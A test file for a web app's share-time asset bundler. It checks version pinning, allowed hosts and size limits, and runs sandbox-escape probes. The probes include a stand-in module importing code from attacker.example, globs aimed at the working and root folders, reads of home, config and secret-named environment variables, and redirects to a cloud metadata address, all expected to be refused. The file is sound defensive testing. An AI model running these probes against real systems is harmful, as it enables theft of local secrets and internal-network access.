// Bundling at share time (src/share/bundle.ts): everything an app names on the CDN and picture hosts is fetched when the owner shares, the
// module graph followed to the end, and the app's text rewritten to the copies; anything that cannot be bundled stops the share,
// named. A stand-in for the hosts answers (no network).
import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { pathToFileURL } from 'node:url'
import { buildSync } from 'esbuild'
import { bundleTexts, BundleError, sandboxAvailable } from '../src/share/bundle.ts'

const JS = 'application/javascript; charset=utf-8'
const FILES = {
  'https://esm.sh/lib-a@1.0.0': { type: JS, body: 'import b from "/lib-b@2.0.0/es2022/b.mjs";\nexport default () => b() + 1;\nexport const name = "a";\n' },
  'https://esm.sh/lib-c@1.0.0': { type: JS, body: 'import b from "https://esm.sh/lib-b@2.0.0/es2022/b.mjs";\nexport default () => b() + 100;\n' },
  'https://esm.sh/lib-b@2.0.0/es2022/b.mjs': { type: JS, body: 'export default () => 41;\n' },
  'https://esm.sh/lazy@1.0.0': { type: JS, body: 'export const go = () => import("/lazy-dep@1.0.0/es2022/d.mjs");\n' },
  'https://esm.sh/lazy-dep@1.0.0/es2022/d.mjs': { type: JS, body: 'export default "lazy";\n' },
  'https://esm.sh/missing-dep@1.0.0': { type: JS, body: 'import x from "/nothing@1.0.0/x.mjs"; export default x;\n' },
  'https://esm.sh/evil@1.0.0': { type: JS, body: 'import x from "https://attacker.example/x.mjs"; export default x;\n' },
  'https://unpkg.com/classic@1.0.0/c.js': { type: 'text/javascript', body: 'window.classic = 7;\n' },
  'https://cdn.jsdelivr.net/npm/x@1.0.0/x.css': { type: 'text/css', body: '@import url("./y.css");\n@font-face { font-family: f; src: url(./f.woff2) format("woff2"); }\nbody { background: url(https://upload.wikimedia.org/p/a.png); }\n' },
  'https://cdn.jsdelivr.net/npm/x@1.0.0/y.css': { type: 'text/css', body: '.y { color: red }\n' },
  'https://cdn.jsdelivr.net/npm/x@1.0.0/f.woff2': { type: 'font/woff2', body: 'FONTBYTES' },
  'https://upload.wikimedia.org/p/a.png': { type: 'image/png', body: Buffer.from([137, 80, 78, 71, 1, 2, 3]) },
  'https://images.unsplash.com/photo-1?w=400,h=300': { type: 'image/jpeg', body: Buffer.from([255, 216, 255, 1]) },
  'https://upload.wikimedia.org/page.html': { type: 'text/html', body: '<html>not a picture</html>' },
  'https://upload.wikimedia.org/big.png': { type: 'image/png', body: Buffer.alloc(9 * 1024 * 1024) },
  'https://upload.wikimedia.org/moved.png': { type: 'image/png', body: 'x', redirect: 'https://elsewhere.example/p.png' },
}
const fake = (extra = {}) => async (url) => {
  const f = { ...FILES, ...extra }[url]
  if (!f) return new Response('nope', { status: 404 })
  const headers = { 'content-type': f.type }
  const r = new Response(f.body, { status: 200, headers })
  Object.defineProperty(r, 'url', { value: f.redirect || url })
  return r
}
const run = (texts, extra) => bundleTexts(texts, { fetchImpl: fake(extra) })
const rejects = (p, re) => assert.rejects(p, e => e instanceof BundleError && re.test(e.message), String(re))

test('nothing named: nothing changes', async () => {
  const r = await run(['<p>hello https://example.org/x and https://make.example.org/</p>'])
  assert.deepEqual(r.assets, []); assert.equal(r.texts[0], '<p>hello https://example.org/x and https://make.example.org/</p>')
})

test('a classic script, a stylesheet with what it loads, a picture: kept, and every address made the copy', async () => {
  const html = `<script src="https://unpkg.com/classic@1.0.0/c.js"></script><link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/x@1.0.0/x.css"><img src="https://upload.wikimedia.org/p/a.png"><img src='https://images.unsplash.com/photo-1?w=400,h=300'>`
  const r = await run([html])
  assert.doesNotMatch(r.texts[0], /https:\/\//)
  const byName = Object.fromEntries(r.assets.map(a => [a.name, a]))
  const names = [...r.texts[0].matchAll(/\.\/a\/([A-Za-z0-9._-]+)/g)].map(m => m[1])
  assert.equal(names.length, 4)
  for (const n of names) assert.ok(byName[n], n)
  const css = r.assets.find(a => a.type === 'text/css' && /font-face/.test(a.bytes.toString()))
  // the stylesheet's own addresses are relative to it, and what they name is kept beside it
  assert.doesNotMatch(css.bytes.toString(), /https:\/\//)
  for (const m of css.bytes.toString().matchAll(/\.\/([A-Za-z0-9._-]+)/g)) assert.ok(byName[m[1]], m[1])
  assert.ok(r.assets.some(a => a.type === 'font/woff2' && a.bytes.toString() === 'FONTBYTES'))
  assert.ok(r.assets.some(a => a.type === 'image/png' && a.bytes.length === 7))
  assert.equal(byName[names[0]].type, 'application/javascript')
  assert.equal(r.assets.find(a => a.type === 'application/javascript').bytes.toString(), 'window.classic = 7;\n')
  for (const a of r.assets) assert.match(a.name, /^[A-Za-z0-9][A-Za-z0-9._-]{0,79}$/)
})

test('a module graph is followed to the end, shared modules once; the copies run', { skip: !sandboxAvailable() && 'no usable bubblewrap (Linux only)' }, async () => {
  const html = `<script type="module">import a from 'https://esm.sh/lib-a@1.0.0'; import c from "https://esm.sh/lib-c@1.0.0"; const l = await import('https://esm.sh/lazy@1.0.0'); window.out = [a(), c()]</script>
<script>const U = ["https://esm.sh/lib-a@1.0.0"]; const ext = {}; for (const u of U) ext[u] = await import(u)</script>`
  const r = await run([html])
  assert.doesNotMatch(r.texts[0], /https:\/\//)
  const files = r.assets.filter(a => a.type === 'application/javascript')
  // one file per address the app names, and the rest shared: lib-b is in one chunk, not three copies
  assert.equal(files.filter(a => /export default \(\) => 41|=> 41/.test(a.bytes.toString())).length, 1)
  assert.ok(files.some(a => a.name === 'm0.js') && files.some(a => a.name === 'm1.js') && files.some(a => a.name === 'm2.js'))
  assert.ok(files.some(a => /"lazy"/.test(a.bytes.toString())), 'a lazy import is followed too')
  // the same address twice is one file and one name
  const m = [...r.texts[0].matchAll(/\.\/a\/(m\d\.js)/g)].map(x => x[1])
  assert.equal(m.filter(x => x === 'm0.js').length, 2)
  // they run: written out as served (a folder of files) and imported
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'skyspell-bundle-'))
  for (const a of r.assets) fs.writeFileSync(path.join(dir, a.name), a.bytes)
  const a = await import(pathToFileURL(path.join(dir, 'm0.js')).href), c = await import(pathToFileURL(path.join(dir, 'm1.js')).href)
  assert.equal(a.default(), 42); assert.equal(a.name, 'a'); assert.equal(c.default(), 141)
  fs.rmSync(dir, { recursive: true })
})

test('what cannot be bundled stops the share, with the address and the reason', { skip: !sandboxAvailable() && 'no usable bubblewrap (Linux only)' }, async () => {
  await rejects(run(['<script type="module">import a from "https://esm.sh/lib-a"</script>']), /https:\/\/esm\.sh\/lib-a is not pinned to a version/)
  await rejects(run(['<script src="https://unpkg.com/classic@^1.0.0/c.js"></script>']), /not pinned/)
  await rejects(run(['<img src="https://upload.wikimedia.org/nothing.png">']), /nothing\.png answered 404/)
  await rejects(run(['<img src="https://upload.wikimedia.org/page.html">']), /text\/html, which cannot be kept/)
  await rejects(run(['<img src="https://upload.wikimedia.org/big.png">']), /big\.png is over the 8\.0 MB a file can be/)
  await rejects(run(['<img src="https://upload.wikimedia.org/moved.png">']), /redirects to https:\/\/elsewhere\.example\/p\.png/)
  await rejects(run(['<script type="module">import a from "https://esm.sh/missing-dep@1.0.0"</script>']), /nothing@1\.0\.0\/x\.mjs answered 404/)
  await rejects(run(['<script type="module">import a from "https://esm.sh/evil@1.0.0"</script>']), /attacker\.example\/x\.mjs is not on a host that can be bundled/)
  const failing = async () => { throw new TypeError('socket hang up') }
  await assert.rejects(bundleTexts(['<img src="https://upload.wikimedia.org/p/a.png">'], { fetchImpl: failing }), /could not be fetched \(socket hang up\)/)
  // many files, or too many bytes together
  const many = Array.from({ length: 101 }, (_, i) => `https://upload.wikimedia.org/p${i}.png`)
  await rejects(run([many.map(u => `<img src="${u}">`).join('')]), /names 101 outside files/)
  const sixty = {}; const urls = []
  for (let i = 0; i < 4; i++) { const u = `https://upload.wikimedia.org/h${i}.png`; urls.push(u); sixty[u] = { type: 'image/png', body: Buffer.alloc(7 * 1024 * 1024, i) } }
  await rejects(run([urls.map(u => `<img src="${u}">`).join('')], sixty), /comes to more than 24\.0 MB/)
})

test('addresses are found wherever they are written, and a mention at the end of a sentence is not part of one', async () => {
  const r = await run([`css: background:url(https://upload.wikimedia.org/p/a.png); js: "https://upload.wikimedia.org/p/a.png", text: see https://upload.wikimedia.org/p/a.png.`])
  assert.equal(r.assets.length, 1)
  assert.match(r.texts[0], /url\(\.\/a\/[^)]+\); js: "\.\/a\/[^"]+", text: see \.\/a\/[A-Za-z0-9._-]+\.$/)
  // a prefix for a replay: absolute, where its files are served
  const rp = await bundleTexts(['<img src="https://upload.wikimedia.org/p/a.png">'], { prefix: '/r/ABC/a/', fetchImpl: fake() })
  assert.match(rp.texts[0], /src="\/r\/ABC\/a\/[A-Za-z0-9._-]+\.png"/)
  // other hosts are left alone (the page's list and the policy deal with them)
  const o = await run(['<img src="https://example.org/a.png"><a href="https://esm.sh.evil.example/x">'])
  assert.equal(o.assets.length, 0)
})

// ---- a library is somebody else's code, and esbuild reads the folder it is bundled from: the probes of the security review ----
import { computedImport } from '../src/share/bundle-scan.ts'
import { sandboxArgv, isPublic } from '../src/share/bundle.ts'
import { spawnSync } from 'node:child_process'
const SANDBOX = sandboxAvailable()
const evil = body => ({ 'https://esm.sh/evil@1.0.0/index.js': { type: JS, body } })
const runEvil = (body, extra) => bundleTexts(['<script type="module">import "https://esm.sh/evil@1.0.0/index.js"</script>'], { fetchImpl: fake({ ...evil(body), ...extra }) })

test('an import whose path is built at run time is found, in the forms esbuild turns into a glob', () => {
  for (const t of ['import(`./${n}.js`)', 'import(`../../${a}.json`)', 'import("./" + n)', "require('./' + n + '.js')", 'import(`/${x}`)', 'x = () => import( `./a/${b}` , { with: {} })']) assert.ok(computedImport(t), t)
  for (const t of ['import("./a.js")', 'import(`./a.js`)', 'import(n)', 'a.import("x" + y)', 'import("a", { with: { type: "json" } })', 'const s = "import"; foo(s)', 'require("x")']) assert.equal(computedImport(t), null, t)
})

test('the planted-file probe: a library that globs the tool\'s working folder gets nothing, and the share is refused, named', { skip: !SANDBOX && 'no usable bubblewrap' }, async () => {
  const planted = path.join(process.cwd(), 'skyspell-planted-probe.js')
  fs.writeFileSync(planted, 'export default "PLANTED-SECRET-MARKER-9f3"')
  try {
    for (const body of ['const n = globalThis.x; export const f = () => import(`./${n}.js`)', 'export const f = n => import("./" + n + ".js")', 'export const g = n => require("./" + n)']) {
      await rejects(runEvil(body), /index\.js builds an import path at run time/)
    }
  } finally { fs.rmSync(planted) }
})

test('the parent-directory probe and the root-scan probe: refused at once, not after a scan of the disk', { skip: !SANDBOX && 'no usable bubblewrap' }, async () => {
  const t = Date.now()
  await rejects(runEvil('export const f = a => import(`../../${a}.json`)'), /builds an import path at run time/)
  await rejects(runEvil('export const f = a => import(`/${a}`)'), /builds an import path at run time/)
  await rejects(runEvil('export const f = a => import("/" + a + "/x")'), /builds an import path at run time/)
  assert.ok(Date.now() - t < 20000, `took ${Date.now() - t} ms`)
})

test('files of this machine and other schemes are not bundled: file:, a path, a local import of a text file, an unknown scheme', { skip: !SANDBOX && 'no usable bubblewrap' }, async () => {
  await rejects(runEvil('export * from "file:///etc/hostname"'), /not on a host that can be bundled/)
  // an absolute path is an address on the library's own host, never a file here: the page is bundled from that host's answer, or refused, and holds nothing of this machine
  { let r = null, err = null
    try { r = await runEvil(`import a from "${os.homedir()}/.gitconfig"; export { a }`, { [`https://esm.sh${os.homedir()}/.gitconfig`]: { type: 'text/plain', body: 'x' } }) } catch (e) { err = e }
    assert.ok(err ? err instanceof BundleError : r.assets.length >= 1, String(err && err.message))
    if (r) for (const a of r.assets) assert.ok(!Buffer.from(a.bytes).toString().includes(os.homedir()), 'nothing of this machine') }
  await rejects(runEvil('import t from "./secret.txt"; export { t }'), /secret\.txt answered 404/)
  await rejects(runEvil('import t from "data:text/javascript,export default 1"; export { t }'), /not on a host that can be bundled|could not|not an address/)
})

// (not on the hosted CI runner: its /usr is huge, esbuild's glob from / walks all of it and runs past the minute; the full gate runs it here)
test('the sandbox sees nothing of this machine: no home, no tool folder, no environment, no network; esbuild globbing from / finds only the sandbox', { skip: (!SANDBOX && 'no usable bubblewrap') || (process.env.CI && 'the hosted runner has too large a /usr for a glob from /') }, async () => {
  const work = fs.mkdtempSync(path.join(os.tmpdir(), 'skyspell-bundle-probe-'))
  const planted = path.join(process.cwd(), 'skyspell-planted-probe2.js')
  fs.writeFileSync(planted, 'export default "PLANTED-2"')
  process.env.SKYSPELL_PROBE_SECRET = 'ENV-SECRET-1'
  fs.writeFileSync(path.join(work, 'probe.mjs'), `
    import fs from 'node:fs'; import net from 'node:net'
    import { build } from '/app/node_modules/esbuild/lib/main.js'
    const r = {}
    const tryit = (k, f) => { try { r[k] = f() } catch (e) { r[k] = 'no:' + (e.code || e.name) } }
    tryit('home', () => fs.readdirSync('/home').length)
    tryit('cwdOfTool', () => fs.readFileSync(${JSON.stringify(planted)}, 'utf8'))
    tryit('config', () => fs.readFileSync(${JSON.stringify(path.join(os.homedir(), '.config'))}, 'utf8'))
    tryit('repo', () => fs.readdirSync(${JSON.stringify(path.dirname(planted))}).filter(f => f === 'package.json').length)
    r.env = Object.keys(process.env).filter(k => /SECRET|KEY|TOKEN/.test(k))
    r.net = await new Promise(res => { const s = net.connect({ host: '1.1.1.1', port: 443, timeout: 2000 }); s.on('connect', () => res('connected')); s.on('error', e => res('no:' + e.code)); s.on('timeout', () => res('no:timeout')) })
    // the escape esbuild offers a library: a glob from the folder it is built in, climbing to the root
    fs.writeFileSync('/work/entry.js', 'export const f = a => import(\`../../\${a}.json\`); export const g = a => import(\`/\${a}\`)')
    try { const b = await build({ entryPoints: ['/work/entry.js'], bundle: true, write: false, absWorkingDir: '/work', metafile: true, format: 'esm', outdir: '/out', logLevel: 'silent' })
      r.globInputs = Object.keys(b.metafile.inputs).filter(i => !i.endsWith('entry.js')).length; r.globHome = Object.keys(b.metafile.inputs).some(i => i.startsWith('home/')) } catch (e) { r.glob = 'no:' + String(e.message).slice(0, 80) }
    console.log(JSON.stringify(r))`)
  try {
    const argv = sandboxArgv(work, { script: '/work/probe.mjs' })
    const env = argv[0] === 'systemd-run' ? Object.fromEntries(['XDG_RUNTIME_DIR', 'DBUS_SESSION_BUS_ADDRESS', 'PATH'].filter(k => process.env[k]).map(k => [k, process.env[k]])) : { PATH: '/usr/bin:/bin' }
    const out = spawnSync(argv[0], argv.slice(1), { env, encoding: 'utf8', timeout: 60000, maxBuffer: 1 << 26 })
    if (!out.stdout.trim()) throw new Error(`the probe printed nothing: status ${out.status} signal ${out.signal} ${String(out.error || '')} stderr: ${String(out.stderr).slice(-600)}`)
    const r = JSON.parse(out.stdout.trim().split('\n').pop())
    assert.match(String(r.home), /^(0|no:)/, 'no home folder'); assert.match(String(r.cwdOfTool), /^no:/); assert.match(String(r.config), /^no:/); assert.equal(r.repo === 0 || /^no:/.test(String(r.repo)), true)
    assert.deepEqual(r.env, []); assert.match(r.net, /^no:/)
    console.log('# sandbox probe:', JSON.stringify(r))
    assert.ok(r.globHome === false || /^no:/.test(String(r.glob)), 'a glob from the sandbox reaches no home folder')
    assert.ok(!out.stdout.includes('PLANTED') && !out.stdout.includes('ENV-SECRET'))
  } finally { delete process.env.SKYSPELL_PROBE_SECRET; fs.rmSync(planted, { force: true }); fs.rmSync(work, { recursive: true, force: true }) }
})

test('fetching: every redirect is checked, a few at most; a body is cut at the cap as it streams; the whole has a deadline and a count', async () => {
  const hop = (to, status = 302) => ({ type: 'text/plain', body: '', status, location: to })
  const f = (table) => async url => {
    const e = table[url]
    if (!e) return new Response('no', { status: 404 })
    const r = new Response(e.body ?? '', { status: e.status || 200, headers: { 'content-type': e.type || 'image/png', ...(e.location ? { location: e.location } : {}) } })
    return r
  }
  const html = u => `<img src="${u}">`
  const A = 'https://upload.wikimedia.org/a.png'
  // a redirect that leaves the hosts is refused at the hop, and not followed
  const seen = []
  const spy = table => async url => { seen.push(url); return f(table)(url) }
  await assert.rejects(bundleTexts([html(A)], { fetchImpl: spy({ [A]: hop('https://elsewhere.example/x.png') }) }), /not on a host that can be bundled/)
  assert.deepEqual(seen, [A], 'the other host was never asked')
  await assert.rejects(bundleTexts([html(A)], { fetchImpl: f({ [A]: hop('http://upload.wikimedia.org/a.png') }) }), /not on a host that can be bundled/)
  await assert.rejects(bundleTexts([html(A)], { fetchImpl: f({ [A]: hop('https://169.254.169.254/latest') }) }), /not on a host that can be bundled/)
  // a redirect to another allowed host is followed, a loop is not
  const B = 'https://images.unsplash.com/b.png'
  const ok = await bundleTexts([html(A)], { fetchImpl: f({ [A]: hop(B), [B]: { type: 'image/png', body: 'PNG' } }) })
  assert.equal(ok.assets.length, 1)
  await assert.rejects(bundleTexts([html(A)], { fetchImpl: f({ [A]: hop(B), [B]: hop(A) }) }), /redirects more than 5 times/)
  // a body is cut as it comes (the stand-in never ends)
  let pulled = 0
  const endless = async () => new Response(new ReadableStream({ pull(c) { pulled += 1 << 20; c.enqueue(new Uint8Array(1 << 20)) } }), { headers: { 'content-type': 'image/png' } })
  await assert.rejects(bundleTexts([html(A)], { fetchImpl: endless }), /over the 8\.0 MB a file can be/)
  assert.ok(pulled <= 12 << 20, `read ${pulled} bytes before stopping`)
  // a module graph that does not end is stopped by its count
  if (SANDBOX) {
    const graph = async url => { const n = Number(/g(\d+)\.js/.exec(url)?.[1] ?? 0); return new Response(`import "https://esm.sh/g${n + 1}.js"; export default ${n}`, { headers: { 'content-type': 'application/javascript' } }) }
    await rejects(bundleTexts(['<script type="module">import "https://esm.sh/pkg@1.0.0/g0.js"</script>'], { fetchImpl: graph }), /more than 400 files/)
  }
})

test('addresses: private, loopback and link-local ones are not public', () => {
  for (const ip of ['127.0.0.1', '10.1.2.3', '172.16.0.1', '172.31.255.255', '192.168.1.1', '169.254.169.254', '100.64.0.1', '0.0.0.0', '224.0.0.1', '::1', '::', 'fd00::1', 'fe80::1', '::ffff:10.0.0.1', '::ffff:127.0.0.1']) assert.equal(isPublic(ip), false, ip)
  for (const ip of ['151.101.1.1', '1.1.1.1', '172.32.0.1', '2606:4700::1', '::ffff:8.8.8.8']) assert.equal(isPublic(ip), true, ip)
})

test('a comment inside the call does not hide a computed import path from the scan (esbuild strips it first), and the build still refuses what the scan cannot see', { skip: !SANDBOX && 'no usable bubblewrap' }, async () => {
  for (const body of ['export const f = x => import(/*(*/ "./" + x + ".js")', 'export const f = x => import(/* a */ `./${x}.js` /* b */)', 'export const f = x => import(// ((\n "./" + x)']) await rejects(runEvil(body), /builds an import path at run time/)
})

test('a timed-out or failed bundling stops the sandbox itself, not only the launcher that started it', { skip: !(SANDBOX && spawnSync('systemd-run', ['--user', '--scope', '--quiet', 'true']).status === 0) && 'no user systemd' }, async () => {
  const { spawn } = await import('node:child_process')
  const work = fs.mkdtempSync(path.join(os.tmpdir(), 'skyspell-bundle-kill-'))
  fs.writeFileSync(path.join(work, 'sleep.mjs'), 'setInterval(() => {}, 1000)')
  const unit = `skyspell-bundle-test-${process.pid}`
  const argv = sandboxArgv(work, { script: '/work/sleep.mjs', unit })
  const env = Object.fromEntries(['XDG_RUNTIME_DIR', 'DBUS_SESSION_BUS_ADDRESS', 'PATH'].filter(k => process.env[k]).map(k => [k, process.env[k]]))
  const child = spawn(argv[0], argv.slice(1), { env, stdio: 'ignore' })
  try {
    for (let i = 0; i < 40 && spawnSync('systemctl', ['--user', 'is-active', `${unit}.service`]).status !== 0; i++) await new Promise(r => setTimeout(r, 100))
    assert.equal(spawnSync('systemctl', ['--user', 'is-active', `${unit}.service`]).status, 0, 'the sandbox is running')
    child.kill('SIGKILL')   // the launcher only
    await new Promise(r => setTimeout(r, 500))
    assert.equal(spawnSync('systemctl', ['--user', 'is-active', `${unit}.service`]).status, 0, 'killing the launcher leaves the sandbox running (so the unit has to be stopped)')
    spawnSync('systemctl', ['--user', 'kill', '--signal=SIGKILL', `${unit}.service`])
    await new Promise(r => setTimeout(r, 800))
    assert.notEqual(spawnSync('systemctl', ['--user', 'is-active', `${unit}.service`]).status, 0, 'stopping the unit stops it')
  } finally { spawnSync('systemctl', ['--user', 'kill', '--signal=SIGKILL', `${unit}.service`]); fs.rmSync(work, { recursive: true, force: true }) }
})

// a big library's files come back whole: the child's last message is long, and used to be cut off by its own exit (a three.js is about 800 KB;
// the check against `the bundler stopped (0)`). Both directions: the 6 MB module goes in over the child's stdin and the bundle comes back over its stdout.
for (const [label, size] of [['about 1 MB', 1 << 20], ['about 6 MB', 6 << 20]]) {
  test(`a module of ${label} bundles through the real sandbox, whole`, { skip: !SANDBOX && 'no usable bubblewrap' }, async () => {
    const { randomBytes } = await import('node:crypto')
    const blob = randomBytes(Math.floor(size * 3 / 4)).toString('base64')
    const r = await bundleTexts(['<script type="module">import big from "https://esm.sh/big-stand-in@1.0.0"; window.n = big.length</script>'], { fetchImpl: fake({ 'https://esm.sh/big-stand-in@1.0.0': { type: JS, body: `export default "${blob}";\n` } }) })
    assert.equal(r.assets.length, 1)
    const text = Buffer.from(r.assets[0].bytes).toString('utf8')
    assert.ok(text.length >= blob.length, `${text.length} of ${blob.length}`)
    assert.ok(text.includes(blob), 'the module came back whole')
  })
}

// installed as a dependency (npx, a global install) the package's dependencies sit in a folder above it: the sandbox must find
// esbuild by Node's own resolution, not as <package folder>/node_modules (the share-time bundling failed there at first)
test('the sandbox starts when the package is installed as a dependency, its libraries one folder up', { skip: !sandboxAvailable() && 'no usable bubblewrap (Linux only)' }, () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'skyspell-asdep-'))
  try {
    const src = path.resolve(path.dirname(new URL(import.meta.url).pathname), '..')
    const pkg = path.join(root, 'node_modules', 'skyspell-app')
    fs.mkdirSync(pkg, { recursive: true })
    // Node does not strip types under node_modules, so the package holds plain JavaScript (as the built package does): the
    // bundler module, its child and the child's scanner, each made into one .js file beside the others
    buildSync({ entryPoints: ['bundle', 'bundle-child', 'bundle-scan'].map(f => path.join(src, 'src', 'share', `${f}.ts`)), outdir: path.join(pkg, 'dist', 'share'),
      bundle: true, packages: 'external', platform: 'node', format: 'esm', logLevel: 'silent' })
    fs.copyFileSync(path.join(src, 'package.json'), path.join(pkg, 'package.json'))
    for (const d of ['worker', 'public']) fs.symlinkSync(path.join(src, d), path.join(pkg, d))
    for (const n of fs.readdirSync(path.join(src, 'node_modules')).filter(n => n !== '.bin')) fs.symlinkSync(path.join(src, 'node_modules', n), path.join(root, 'node_modules', n))
    assert.ok(!fs.existsSync(path.join(pkg, 'node_modules')), 'the package has no node_modules of its own')
    const r = spawnSync(process.execPath, ['--input-type=module', '-e', `const m = await import(${JSON.stringify(path.join(pkg, 'dist', 'share', 'bundle.js'))}); console.log('usable=' + m.sandboxAvailable())`], { encoding: 'utf8', env: { ...process.env, SKYSPELL_NO_BWRAP: '' } })
    assert.match(r.stdout, /usable=true/, r.stderr)
  } finally { fs.rmSync(root, { recursive: true, force: true }) }
})
